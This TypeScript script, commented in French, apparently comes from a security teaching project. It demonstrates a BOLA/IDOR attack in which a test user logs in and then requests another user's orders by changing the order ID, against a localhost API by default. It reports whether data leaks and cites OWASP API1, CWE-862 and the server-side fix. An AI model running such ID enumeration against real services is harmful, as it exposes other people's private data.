// scripts/attacks/03-bola.ts
// Scénario 3 — BOLA (Broken Object Level Authorization) (OWASP API1 / CWE-862)
// Alice accède aux commandes de Bob en changeant l'identifiant de ressource

const API_BASE = process.env['API_BASE'] ?? 'http://localhost:3000';

async function attackBola(): Promise<void> {
  console.log('\n=== SCÉNARIO 3 : BOLA — Broken Object Level Authorization ===\n');

  // Étape 1 : Alice se connecte avec ses propres identifiants
  const aliceLogin = await fetch(`${API_BASE}/auth/login`, {
    method:  'POST',
    headers: { 'Content-Type': 'application/json' },
    body:    JSON.stringify({ email: 'alice@example.com', password: 'password123' }),
  });
  const aliceBody = await aliceLogin.json() as { access_token?: string; message?: string };
  if (!aliceBody.access_token) {
    console.log('[1] ✅  Mode sécurisé détecté : token dans cookie httpOnly, non accessible au script.');
    console.log('    En mode sécurisé, le middleware vérifie (orderId AND userId) en base.');
    console.log('\n✅  Attaque BOLA sans objet — ownership vérifié côté serveur.');
    return;
  }
  const aliceToken = aliceBody.access_token;
  console.log('[1] Alice connectée avec ses propres identifiants ✓');

  // Étape 2 : Alice accède à ses propres commandes (légitime)
  const aliceOrders = await fetch(`${API_BASE}/orders`, {
    headers: { Authorization: `Bearer ${aliceToken}` },
  });
  const aliceData = await aliceOrders.json() as { id: number }[];
  console.log(`[2] Commandes légitimes d'Alice :`, aliceData.map((o) => o.id));

  // Étape 3 : Alice tente d'accéder aux commandes de Bob par IDOR
  console.log('\n[3] Tentative d\'accès aux commandes de Bob (orderId=3, 4)...');
  for (const targetId of [3, 4]) {
    const res = await fetch(`${API_BASE}/orders/${targetId}`, {
      headers: { Authorization: `Bearer ${aliceToken}` },
    });
    const data = await res.json();
    if (res.status === 200) {
      console.log(`   ❌  orderId=${targetId} HTTP 200 — données de Bob exposées :`, data);
    } else {
      console.log(`   ✅  orderId=${targetId} HTTP ${res.status} — accès refusé`);
    }
  }

  console.log('\nCatégorie : OWASP API1 — Broken Object Level Authorization');
  console.log('CWE-862 : Missing Authorization');
  console.log('Correction : filtrer par (id=orderId AND userId=req.user.sub) en base');
}

attackBola().catch(console.error);
